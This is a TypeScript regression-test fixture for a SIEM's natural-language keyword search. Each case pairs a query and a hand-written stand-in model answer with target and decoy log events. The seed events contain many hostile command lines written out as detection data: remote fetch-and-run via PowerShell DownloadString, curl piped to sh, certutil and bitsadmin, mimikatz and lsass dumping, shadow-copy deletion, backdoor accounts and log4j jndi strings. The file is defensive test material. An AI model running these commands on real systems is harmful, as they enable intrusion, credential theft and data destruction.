/** ExSIEM — release regression test. */
/**
 * Keyword searches in plain English, each run against real events: one event
 * the search must find, and decoys it must not — each decoy differs from the
 * target by what one part of the question asks for (a word, a family, an
 * address), so a translation that drops or misreads that part returns it.
 *
 * `model` is a stand-in model's answer, hand-written on 2026-12-16 (and 2026-12-21 for round 2) by the
 * Claude session that wrote these cases, in the forms a capable model uses
 * (`logs` prefixes, other spellings, `| head`, reordered terms). It is not the
 * output of a live model, and its author knew the target events; see
 * nl-replayed-model-answers.ts for what that does and does not prove.
 *
 * Used by tests/nl-keyword-searches-find-the-right-events.test.ts and
 * tools/nl-training-set.ts.
 */

export interface SeedEvent {
  message: string;
  source?: string;
  category?: string;
  user?: string;
  host?: string;
  sourceIp?: string;
  level?: string;
  /** The normalized document (ExNorm), as a parser would have written it. */
  normalized?: Record<string, unknown>;
  /** Hours before now; default 0.2. */
  hoursAgo?: number;
}
export interface KeywordCase {
  q: string;
  target: SeedEvent;
  decoys: SeedEvent[];
  model: string;
}

const PS = { source: "Microsoft-Windows-PowerShell/Operational", category: "powershell" };
const WIN = { source: "Microsoft-Windows-Sysmon/Operational", category: "process" };
const LINUX = { source: "auditd", category: "linux" };
const NGINX = { source: "nginx", category: "web" };
const AWS = { source: "aws-cloudtrail", category: "cloud" };
const K8S = { source: "kubernetes-audit", category: "container" };
const DNS = { source: "bind-dns", category: "dns" };
const MAIL = { source: "exchange-online-email", category: "email" };
const CRON = { source: "cron", category: "scheduler" };
const SSHD = { source: "sshd", category: "authentication" };
const WINSEC = { source: "Microsoft-Windows-Security-Auditing", category: "authentication" };

export const KEYWORD_CASES: KeywordCase[] = [
  // ── Words that were dropped once a family was read ──
  { q: "powershell downloadstring", model: `powershell "downloadstring" last 24h`,
    target: { ...PS, message: "powershell.exe -nop -c IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')" },
    decoys: [{ ...PS, message: "powershell.exe -c Get-Process | Sort-Object CPU" }, { ...WIN, message: "chrome.exe fetched DownloadString.html" }] },
  { q: "union select in web logs", model: `web "union select" last 24h`,
    target: { ...NGINX, message: "GET /item.php?id=1 UNION SELECT username,password FROM users HTTP/1.1 200" },
    decoys: [{ ...NGINX, message: "GET /item.php?id=1 ORDER BY 3 HTTP/1.1 200" }, { ...LINUX, message: "mysql: UNION SELECT run by report job" }] },
  { q: "cron jobs running wget", model: `scheduler "wget" last 24h`,
    target: { ...CRON, message: "CRON[2211]: (www-data) CMD (wget -q http://203.0.113.9/x -O /tmp/.x)" },
    decoys: [{ ...CRON, message: "CRON[2212]: (root) CMD (run-parts /etc/cron.hourly)" }, { ...NGINX, message: "GET /index.html 200 \"Wget/1.21\"" }] },
  { q: "error code 0xc000006a", model: `"0xc000006a" last 24h`,
    target: { ...WINSEC, level: "info", message: "An account failed to log on. Status: 0xc000006d Sub Status: 0xc000006a" },
    decoys: [{ ...WINSEC, level: "info", message: "An account failed to log on. Status: 0xc000006d Sub Status: 0xc0000064" }] },
  { q: "disk full errors", model: `level=error "disk" "full" last 24h`,
    target: { source: "kernel", category: "linux", level: "error", message: "EXT4-fs error: disk full on /dev/sda1, write failed" },
    decoys: [{ source: "kernel", category: "linux", level: "error", message: "EXT4-fs error: I/O error on /dev/sdb" }, { source: "kernel", category: "linux", level: "info", message: "disk almost full on /dev/sda1 (92%)" }] },
  { q: "kubectl exec into pods", model: `container "kubectl" "exec" last 24h`,
    target: { ...K8S, message: "kubectl exec -it payments-7d9 -- /bin/sh by user dev-ci" },
    decoys: [{ ...K8S, message: "kubectl get pods -n payments by user dev-ci" }] },
  { q: "aws root account login", model: `aws "root" last 24h`,
    target: { ...AWS, user: "root", message: "ConsoleLogin Success for Root account from 198.51.100.20" },
    decoys: [{ ...AWS, user: "alice", message: "ConsoleLogin Success for IAMUser alice from 198.51.100.21" }] },
  { q: "dns queries to duckdns.org", model: `dns "duckdns.org" last 24h`,
    target: { ...DNS, message: "query: c2-node.duckdns.org IN A from 10.1.4.20" },
    // Not a web event naming duckdns.org as a decoy: "dns" is in "duckdns", and a
    // family word matches the family OR the word, so that event is rightly found.
    decoys: [{ ...DNS, message: "query: updates.example.com IN A from 10.1.4.20" }] },
  { q: "emails with .iso attachments", model: `email ".iso" last 24h`,
    target: { ...MAIL, message: "Delivered message from billing@vendor.example attachment invoice_0412.iso (1.2MB)" },
    decoys: [{ ...MAIL, message: "Delivered message from billing@vendor.example attachment invoice_0412.pdf (88KB)" }] },
  { q: "quarantined emails", model: `email "quarantined" last 24h`,
    target: { ...MAIL, message: "Message from promo@offers.example quarantined: high confidence phish" },
    decoys: [{ ...MAIL, message: "Message from promo@offers.example delivered to inbox" }] },

  // ── Words that were ORed, or read as a field ──
  { q: "find user agent python-requests", model: `"python-requests" last 24h | head 100`,
    target: { ...NGINX, message: "GET /api/v1/users 200 \"python-requests/2.31.0\"" },
    decoys: [{ ...NGINX, message: "GET /api/v1/users 200 \"Mozilla/5.0\" user agent ok" }] },
  { q: "search for invoice.pdf", model: `"invoice.pdf" last 24h`,
    target: { ...MAIL, message: "attachment invoice.pdf scanned clean" },
    decoys: [{ ...MAIL, user: "invoice", message: "attachment statement.pdf scanned clean" }] },
  { q: "anything related to log4shell", model: `"log4shell" last 24h`,
    target: { ...NGINX, message: "WAF rule 944150 log4shell pattern ${jndi:ldap://x} blocked" },
    // (A host NAMED log4shell would rightly be found: a keyword matches anywhere.)
    decoys: [{ ...NGINX, message: "GET / log4j-core 2.17.1 version scan" }] },
  { q: "curl or wget downloads", model: `("curl" OR "wget") last 24h`,
    target: { ...LINUX, message: "execve: curl -s http://203.0.113.9/p.sh | sh" },
    decoys: [{ ...LINUX, message: "execve: tar -xzf backup.tgz downloads/" }] },
  { q: "qakbot or icedid", model: `("qakbot" OR "icedid") last 24h`,
    target: { source: "crowdstrike-falcon", category: "endpoint", message: "Detection: IcedID loader blocked on fin-ws-12" },
    decoys: [{ source: "crowdstrike-falcon", category: "endpoint", message: "Detection: Emotet loader blocked on fin-ws-12" }] },
  // CloudTrail writes "SecurityGroup" as one word: `"security group"` with a space finds nothing.
  { q: "security group opened to 0.0.0.0/0", model: `aws "0.0.0.0/0" "securitygroup" last 24h`,
    target: { ...AWS, sourceIp: "198.51.100.30", message: "AuthorizeSecurityGroupIngress sg-0a12 port 22 cidr 0.0.0.0/0" },
    decoys: [{ ...AWS, sourceIp: "198.51.100.31", message: "AuthorizeSecurityGroupIngress sg-0a12 port 22 cidr 10.0.0.0/8" }] },

  // ── Command lines and identifiers kept whole ──
  { q: "sekurlsa::logonpasswords", model: `"sekurlsa::logonpasswords" last 24h`,
    target: { ...WIN, message: "CommandLine: mimikatz.exe \"privilege::debug\" \"sekurlsa::logonpasswords\" exit" },
    decoys: [{ ...WINSEC, message: "An account was successfully logged on. logonpasswords policy ok" }] },
  { q: "certutil -urlcache", model: `"certutil" "-urlcache" last 24h`,
    target: { ...WIN, message: "CommandLine: certutil.exe -urlcache -split -f http://203.0.113.9/b.exe b.exe" },
    decoys: [{ ...WIN, message: "CommandLine: certutil.exe -hashfile setup.msi SHA256" }] },
  { q: "whoami /priv", model: `"whoami" "/priv" last 24h`,
    target: { ...WIN, message: "CommandLine: whoami.exe /priv" },
    decoys: [{ ...WIN, message: "CommandLine: whoami.exe /groups" }] },
  { q: "nltest /domain_trusts", model: `"nltest" "/domain_trusts" last 24h`,
    target: { ...WIN, message: "CommandLine: nltest.exe /domain_trusts /all_trusts" },
    decoys: [{ ...WIN, message: "CommandLine: nltest.exe /dclist:corp" }] },
  { q: "powershell.exe -encodedcommand", model: `"powershell.exe" "-encodedcommand" last 24h`,
    target: { ...WIN, message: "CommandLine: powershell.exe -EncodedCommand SQBFAFgA" },
    decoys: [{ ...WIN, message: "CommandLine: powershell.exe -File C:\\scripts\\backup.ps1" }] },
  { q: "find powershell -nop -w hidden", model: `powershell "-nop" "hidden" last 24h`,
    target: { ...PS, message: "powershell.exe -nop -w hidden -c iex $s" },
    decoys: [{ ...PS, message: "powershell.exe -nop -c Get-Date" }] },
  { q: "certutil downloading files", model: `"certutil" last 24h`,
    target: { ...WIN, message: "CommandLine: certutil.exe -urlcache -f http://x/y.dll y.dll" },
    decoys: [{ ...WIN, message: "CommandLine: bitsadmin /transfer j http://x/y.dll" }] },
  { q: "bitsadmin /transfer", model: `"bitsadmin" "/transfer" last 24h`,
    target: { ...WIN, message: "CommandLine: bitsadmin.exe /transfer job1 http://203.0.113.9/a.exe C:\\Users\\Public\\a.exe" },
    decoys: [{ ...WIN, message: "CommandLine: bitsadmin.exe /list /allusers" }] },
  { q: "regsvr32 scrobj.dll", model: `"regsvr32" "scrobj.dll" last 24h`,
    target: { ...WIN, message: "CommandLine: regsvr32.exe /s /n /u /i:http://x/a.sct scrobj.dll" },
    decoys: [{ ...WIN, message: "CommandLine: regsvr32.exe /s C:\\Program Files\\App\\plugin.dll" }] },
  { q: "vssadmin delete shadows", model: `"vssadmin" "delete shadows" last 24h`,
    target: { ...WIN, message: "CommandLine: vssadmin.exe delete shadows /all /quiet" },
    decoys: [{ ...WIN, message: "CommandLine: vssadmin.exe list shadows" }] },
  { q: "bcdedit recoveryenabled no", model: `"bcdedit" "recoveryenabled" last 24h`,
    target: { ...WIN, message: "CommandLine: bcdedit.exe /set {default} recoveryenabled No" },
    decoys: [{ ...WIN, message: "CommandLine: bcdedit.exe /enum" }] },
  { q: "net localgroup administrators", model: `"net" "localgroup" "administrators" last 24h`,
    target: { ...WIN, message: "CommandLine: net.exe localgroup administrators backdoor /add" },
    decoys: [{ ...WIN, message: "CommandLine: net.exe localgroup \"Remote Desktop Users\"" }] },
  { q: "net user /add", model: `"net" "user" "/add" last 24h`,
    target: { ...WIN, message: "CommandLine: net.exe user svc_update P@ssw0rd! /add" },
    decoys: [{ ...WIN, message: "CommandLine: net.exe user svc_update /domain" }] },
  { q: "invoke-mimikatz", model: `"invoke-mimikatz" last 24h`,
    target: { ...PS, message: "ScriptBlock: Invoke-Mimikatz -DumpCreds" },
    decoys: [{ ...PS, message: "ScriptBlock: Invoke-WebRequest https://intranet/health" }] },
  { q: "stratum+tcp connections", model: `"stratum+tcp" last 24h`,
    target: { ...LINUX, message: "execve: ./xmrig -o stratum+tcp://pool.example:3333 -u wallet" },
    decoys: [{ ...LINUX, message: "connect: tcp 10.1.4.20 -> 198.51.100.40:3333" }] },
  { q: "error code 0x80070005", model: `"0x80070005" last 24h`,
    target: { source: "Microsoft-Windows-WindowsUpdateClient", category: "system", level: "error", message: "Installation Failure: error 0x80070005" },
    decoys: [{ source: "Microsoft-Windows-WindowsUpdateClient", category: "system", level: "error", message: "Installation Failure: error 0x80240022" }] },
  { q: "search for C:\\Windows\\Temp\\payload.exe", model: `"C:\\Windows\\Temp\\payload.exe" last 24h`,
    target: { ...WIN, message: "Image: C:\\Windows\\Temp\\payload.exe ParentImage: C:\\Windows\\System32\\cmd.exe" },
    decoys: [{ ...WIN, message: "Image: C:\\Windows\\System32\\payload_check.exe" }] },
  { q: "requests for /admin/login.php", model: `web "/admin/login.php" last 24h`,
    target: { ...NGINX, message: "POST /admin/login.php HTTP/1.1 401" },
    decoys: [{ ...NGINX, message: "POST /user/login.php HTTP/1.1 200" }] },
  { q: "path traversal ../../etc/passwd", model: `"../../etc/passwd" last 24h`,
    target: { source: "modsecurity-waf", category: "waf", message: "GET /download?file=../../etc/passwd blocked by rule 930100" },
    decoys: [{ source: "modsecurity-waf", category: "waf", message: "GET /download?file=report.pdf allowed" }] },
  { q: "/etc/shadow access", model: `"/etc/shadow" last 24h`,
    target: { ...LINUX, message: "type=PATH name=/etc/shadow nametype=NORMAL comm=cat" },
    decoys: [{ ...LINUX, message: "type=PATH name=/etc/hosts nametype=NORMAL comm=cat" }] },
  { q: "authorized_keys changes", model: `"authorized_keys" last 24h`,
    target: { ...LINUX, message: "type=PATH name=/root/.ssh/authorized_keys nametype=CREATE" },
    decoys: [{ ...LINUX, message: "type=PATH name=/root/.ssh/known_hosts nametype=CREATE" }] },
  { q: "chmod 777", model: `"chmod" "777" last 24h`,
    target: { ...LINUX, message: "execve: chmod 777 /var/www/uploads/shell.php" },
    decoys: [{ ...LINUX, message: "execve: chmod 644 /var/www/uploads/index.html" }] },
  { q: "rm -rf commands", model: `"rm -rf" last 24h`,
    target: { ...LINUX, message: "execve: rm -rf /var/log/nginx" },
    decoys: [{ ...LINUX, message: "execve: rm /tmp/session.lock" }] },

  // ── Tools, malware and techniques by name ──
  { q: "logs mentioning cobalt strike", model: `"cobalt strike" last 24h`,
    // Not from a source named crowdstrike: "strike" is in it, and a keyword matches the source too.
    target: { source: "sentinelone", category: "endpoint", message: "Cobalt Strike beacon detected in rundll32.exe" },
    decoys: [{ source: "sentinelone", category: "endpoint", message: "Cobalt blue theme pack installed" }] },
  { q: "lsass dumps with procdump", model: `"procdump" "lsass" last 24h`,
    target: { ...WIN, message: "CommandLine: procdump64.exe -ma lsass.exe C:\\temp\\l.dmp" },
    decoys: [{ ...WIN, message: "CommandLine: procdump64.exe -ma w3wp.exe C:\\temp\\w.dmp" }] },
  { q: "log4j jndi lookups", model: `"log4j" "jndi" last 24h`,
    target: { ...NGINX, message: "GET / User-Agent: ${jndi:ldap://203.0.113.9/a} log4j probe" },
    decoys: [{ ...NGINX, message: "GET / log4j version check 2.17.1" }] },
  { q: "kernel panic messages", model: `"kernel panic" last 24h`,
    target: { source: "kernel", category: "linux", message: "Kernel panic - not syncing: Fatal exception" },
    decoys: [{ source: "kernel", category: "linux", message: "kernel: watchdog: BUG: soft lockup" }] },
  { q: "oom killer events", model: `"oom" "killer" last 24h`,
    target: { source: "kernel", category: "linux", message: "Out of memory: oom-killer invoked, killed process 4411 (java)" },
    decoys: [{ source: "kernel", category: "linux", message: "oom_score_adj set to -1000 for sshd" }] },
  { q: "ngrok tunnels", model: `"ngrok" last 24h`,
    target: { ...WIN, message: "CommandLine: ngrok.exe tcp 3389 --authtoken x" },
    decoys: [{ ...WIN, message: "CommandLine: ssh.exe -R 3389:localhost:3389 jump" }] },
  { q: "anydesk or teamviewer", model: `("anydesk" OR "teamviewer") last 24h`,
    target: { ...WIN, message: "Image: C:\\Users\\bob\\Downloads\\AnyDesk.exe" },
    decoys: [{ ...WIN, message: "Image: C:\\Program Files\\Zoom\\Zoom.exe" }] },
  { q: "sharphound", model: `"sharphound" last 24h`,
    target: { ...WIN, message: "Image: C:\\temp\\SharpHound.exe -c All" },
    decoys: [{ ...WIN, message: "Image: C:\\temp\\Sharp.exe" }] },
  { q: "rubeus", model: `"rubeus" last 24h`,
    target: { ...WIN, message: "CommandLine: Rubeus.exe kerberoast /outfile:h.txt" },
    decoys: [{ ...WIN, message: "CommandLine: klist.exe tickets" }] },
  { q: "lazagne", model: `"lazagne" last 24h`,
    target: { ...WIN, message: "Image: C:\\temp\\lazagne.exe all" },
    decoys: [{ ...WIN, message: "Image: C:\\temp\\lazy.exe" }] },
  { q: "dcsync", model: `"dcsync" last 24h`,
    target: { ...WIN, message: "lsadump::dcsync /domain:corp.local /user:krbtgt" },
    decoys: [{ ...WIN, message: "repadmin /syncall dc01" }] },
  { q: "xmrig", model: `"xmrig" last 24h`,
    target: { ...LINUX, message: "execve: /tmp/.x/xmrig --donate-level 1" },
    decoys: [{ ...LINUX, message: "execve: /usr/bin/top -b -n 1" }] },
  { q: "show me anything about emotet", model: `"emotet" last 24h`,
    target: { source: "crowdstrike-falcon", category: "endpoint", message: "Detection: Emotet dropper quarantined" },
    decoys: [{ source: "crowdstrike-falcon", category: "endpoint", message: "Detection: generic dropper quarantined" }] },
  { q: "connections to pastebin.com", model: `"pastebin.com" last 24h`,
    target: { source: "zscaler-proxy", category: "web", message: "CONNECT pastebin.com:443 allowed user=bob" },
    decoys: [{ source: "zscaler-proxy", category: "web", message: "CONNECT pastebin.example:443 allowed user=bob" }] },
  { q: "events that mention evil.example.com", model: `"evil.example.com" last 24h`,
    target: { source: "zscaler-proxy", category: "web", message: "GET https://evil.example.com/a blocked" },
    decoys: [{ source: "zscaler-proxy", category: "web", message: "GET https://example.com/evil blocked" }] },

  // ── Quoted phrases, with other conditions ──
  { q: "show events containing \"access denied\"", model: `"access denied" last 24h`,
    target: { ...LINUX, message: "nginx: open() \"/srv/a\" failed (13: Access denied)" },
    decoys: [{ ...LINUX, message: "access granted, denied list empty" }] },
  { q: "find \"failed password for invalid user\"", model: `ssh "failed password for invalid user" last 24h`,
    target: { ...SSHD, message: "Failed password for invalid user oracle from 198.51.100.50 port 51122 ssh2" },
    decoys: [{ ...SSHD, message: "Failed password for root from 198.51.100.50 port 51122 ssh2" }] },
  { q: "messages with \"permission denied\" on web01", model: `"permission denied" host:web01 last 24h`,
    target: { ...LINUX, host: "web01", message: "bash: /opt/app/run.sh: Permission denied" },
    decoys: [{ ...LINUX, host: "web02", message: "bash: /opt/app/run.sh: Permission denied" }, { ...LINUX, host: "web01", message: "bash: /opt/app/run.sh: started" }] },
  { q: "find \"invalid user\" from 198.51.100.60", model: `"invalid user" src:198.51.100.60 last 24h`,
    target: { ...SSHD, sourceIp: "198.51.100.60", message: "Invalid user admin from 198.51.100.60 port 40022" },
    decoys: [{ ...SSHD, sourceIp: "198.51.100.61", message: "Invalid user admin from 198.51.100.61 port 40022" }] },
  { q: "\"segmentation fault\" yesterday", model: `"segmentation fault" yesterday`,
    target: { source: "kernel", category: "linux", hoursAgo: -1, message: "app[2011]: segmentation fault at 0 ip 00007f" },
    decoys: [{ source: "kernel", category: "linux", message: "app[2012]: segmentation fault at 0 ip 00007f" }] },
  { q: "search \"brute\" in the last hour", model: `"brute" last 1h`,
    target: { ...SSHD, hoursAgo: 0.3, message: "fail2ban: brute force ban 198.51.100.70" },
    decoys: [{ ...SSHD, hoursAgo: 5, message: "fail2ban: brute force ban 198.51.100.71" }] },
  { q: "look for fin-db-07", model: `"fin-db-07" last 24h`,
    target: { source: "postgres", category: "database", host: "fin-db-07", message: "checkpoint complete" },
    decoys: [{ source: "postgres", category: "database", host: "fin-db-08", message: "checkpoint complete" }] },
  { q: "search for ZX-4411", model: `"ZX-4411" last 24h`,
    target: { source: "custom-app", category: "application", message: "order ZX-4411 refund approved" },
    decoys: [{ source: "custom-app", category: "application", message: "order ZX-4412 refund approved" }] },
  { q: "find jsmith", model: `"jsmith" last 24h`,
    target: { ...WINSEC, user: "jsmith", message: "An account was successfully logged on." },
    decoys: [{ ...WINSEC, user: "jsmyth", message: "An account was successfully logged on." }] },
  { q: "event 4688 with cmd.exe", model: `eventid:4688 "cmd.exe" last 24h`,
    target: { ...WINSEC, category: "process", normalized: { winlog: { event_id: "4688" } }, message: "A new process has been created. New Process Name: C:\\Windows\\System32\\cmd.exe" },
    decoys: [{ ...WINSEC, category: "process", normalized: { winlog: { event_id: "4688" } }, message: "A new process has been created. New Process Name: C:\\Windows\\System32\\notepad.exe" },
      { ...WINSEC, category: "process", normalized: { winlog: { event_id: "4689" } }, message: "A process has exited. Process Name: C:\\Windows\\System32\\cmd.exe" }] },
  { q: "logs containing segfault", model: `"segfault" last 24h`,
    target: { source: "kernel", category: "linux", message: "php-fpm[881]: segfault at 10 ip 0000" },
    decoys: [{ source: "kernel", category: "linux", message: "php-fpm[881]: child exited" }] },
  { q: "search for svchost.exe in temp", model: `"svchost.exe" "temp" last 24h`,
    target: { ...WIN, message: "Image: C:\\Users\\bob\\AppData\\Local\\Temp\\svchost.exe" },
    decoys: [{ ...WIN, message: "Image: C:\\Windows\\System32\\svchost.exe -k netsvcs" }] },
  // ── Round 2 (2026-12-21): misreadings found running 116 more searches ──
  { q: "kubernetes pods running as privileged", model: `kubernetes privileged last 24h`,
    target: { ...K8S, message: "pod payments-7f created with securityContext.privileged=true" },
    decoys: [{ ...LINUX, message: "sudo: alice : TTY=pts/0 ; COMMAND=/bin/ls (privileged)" }] },
  { q: "docker containers started with --privileged", model: `container "--privileged" last 24h`,
    target: { source: "docker", category: "container", message: "docker run --privileged -v /:/host alpine sh" },
    decoys: [{ source: "docker", category: "container", message: "docker run -d nginx:latest" }, { ...LINUX, message: "sudo -i: privileged shell opened for alice" }] },
  { q: "event id 4720 user created", model: `eventid:4720 last 24h`,
    target: { ...WINSEC, category: "iam", normalized: { winlog: { event_id: "4720" } }, message: "A user account was created. New Account: tmpadmin" },
    decoys: [{ ...WINSEC, category: "iam", normalized: { winlog: { event_id: "4722" } }, message: "A user account was enabled. Target Account: tmpadmin" }] },
  { q: "user added to domain admins", model: `"domain admins" "member was added" last 24h`,
    target: { ...WINSEC, category: "iam", normalized: { winlog: { event_id: "4728" } }, message: "A member was added to a security-enabled global group. Group Name: Domain Admins" },
    decoys: [{ ...WINSEC, category: "iam", normalized: { winlog: { event_id: "4728" } }, message: "A member was added to a security-enabled global group. Group Name: Backup Operators" }] },
  { q: "logs with the string \"access denied\" from fileserver01", model: `"access denied" host:fileserver01 last 24h`,
    target: { source: "windows-file-server", category: "file", host: "fileserver01", message: "Access denied to \\\\fileserver\\finance for CORP\\bob" },
    decoys: [{ source: "windows-file-server", category: "file", host: "fileserver02", message: "Access denied to \\\\fileserver\\finance for CORP\\bob" }] },
  { q: "phishing emails from paypa1.com", model: `phishing "paypa1.com" last 24h`,
    target: { source: "proofpoint", category: "phishing", message: "phishing message from support@paypa1.com quarantined" },
    decoys: [{ source: "proofpoint", category: "phishing", message: "phishing message from billing@amaz0n.co quarantined" }] },
  { q: "fortigate ips detections for log4j", model: `fortigate "log4j" last 24h`,
    target: { source: "fortigate", category: "ips", message: "IPS signature Apache.Log4j.Error.Log.Remote.Code.Execution detected" },
    decoys: [{ source: "fortigate", category: "ips", message: "IPS signature HTTP.URI.SQL.Injection detected" }] },
  { q: "invoke-expression in script block logs", model: `powershell "invoke-expression" last 24h`,
    target: { ...PS, message: "Creating Scriptblock text (1 of 1): Invoke-Expression $payload" },
    decoys: [{ ...PS, message: "Creating Scriptblock text (1 of 1): Get-Date" }] },
  { q: "out of memory killer on k8s nodes", model: `container "out of memory" "oom-killer" last 24h`,
    target: { source: "kubelet", category: "container", host: "node-3", message: "Out of memory: Killed process 4411 (java), oom-killer invoked" },
    decoys: [{ source: "kubelet", category: "container", host: "node-4", message: "memory usage 80% of allocatable" }, { source: "kernel", category: "linux", host: "db-01", message: "Out of memory: Killed process 22 (postgres), oom-killer invoked" }] },
  { q: "ntp failures", model: `"ntp" failed last 24h`,
    target: { source: "chronyd", category: "time", message: "ntp: synchronisation failed, no server reachable" },
    decoys: [{ source: "chronyd", category: "time", message: "ntp: selected source 10.0.0.1" }] },
  { q: "golden ticket indicators", model: `"golden ticket" last 24h`,
    target: { source: "defender-for-identity", category: "identity", message: "Suspected Golden Ticket usage (encryption downgrade) on dc01" },
    decoys: [{ source: "defender-for-identity", category: "identity", message: "Suspected Golden SAML certificate export" }] },
  { q: "brute force against admin account", model: `bruteforce "admin" last 24h`,
    target: { ...SSHD, message: "fail2ban: brute force detected for user admin from 198.51.100.9" },
    decoys: [{ ...SSHD, message: "fail2ban: brute force detected for user oracle from 198.51.100.9" }] },
  { q: "aws iam CreateAccessKey calls", model: `aws "CreateAccessKey" last 24h`,
    target: { ...AWS, message: "iam.amazonaws.com CreateAccessKey userName=ci-deploy" },
    decoys: [{ ...AWS, message: "iam.amazonaws.com ListAccessKeys userName=ci-deploy" }] },
  { q: "http 403 responses on /api/admin", model: `web "403" "/api/admin" last 24h`,
    target: { ...NGINX, message: "GET /api/admin/users HTTP/1.1 403 162" },
    decoys: [{ ...NGINX, message: "GET /api/admin/users HTTP/1.1 200 512" }, { ...NGINX, message: "GET /login HTTP/1.1 403 88" }] },
  { q: "procdump targeting lsass", model: `"procdump" "lsass" last 24h`,
    target: { ...WIN, message: "CommandLine: procdump.exe -ma lsass.exe out.dmp" },
    decoys: [{ ...WIN, message: "CommandLine: procdump.exe -ma w3wp.exe out.dmp" }] },
  { q: "sysmon event 3 network connections from excel.exe", model: `sysmon eventid:3 "excel.exe" last 24h`,
    target: { ...WIN, normalized: { winlog: { event_id: "3" } }, message: "Network connection detected: Image: C:\\Program Files\\Microsoft Office\\EXCEL.EXE DestinationIp: 203.0.113.5" },
    decoys: [{ ...WIN, normalized: { winlog: { event_id: "1" } }, message: "Process Create: Image: C:\\Program Files\\Microsoft Office\\EXCEL.EXE" }] },
  { q: "files renamed to .locked", model: `".locked" last 24h`,
    target: { ...WIN, message: "FileCreate: C:\\share\\Q3.xlsx.locked" },
    decoys: [{ ...WIN, message: "FileCreate: C:\\share\\Q3.xlsx" }] },
  { q: "usb mass storage on finance laptops", model: `"usb" "mass storage" "finance" last 24h`,
    target: { ...WINSEC, category: "device", host: "finance-lt-07", message: "USB Mass Storage device connected: Kingston DataTraveler" },
    decoys: [{ ...WINSEC, category: "device", host: "eng-lt-03", message: "USB Mass Storage device connected: Kingston DataTraveler" },
      { ...WINSEC, category: "device", host: "finance-lt-07", message: "USB keyboard connected" }] },
  { q: "slack file shared externally", model: `"slack" "shared" last 24h`,
    target: { source: "slack-audit", category: "saas", message: "file_shared_externally: Q3-plan.pdf by alice" },
    decoys: [{ source: "slack-audit", category: "saas", message: "file_uploaded: Q3-plan.pdf by alice" }] },
  { q: "duo push fraud reports", model: `duo "push" "fraud" last 24h`,
    target: { source: "duo", category: "authentication", message: "Duo Push: user marked the request as fraud (jdoe)" },
    decoys: [{ source: "duo", category: "authentication", message: "Duo Push: request approved (jdoe)" }] },
];
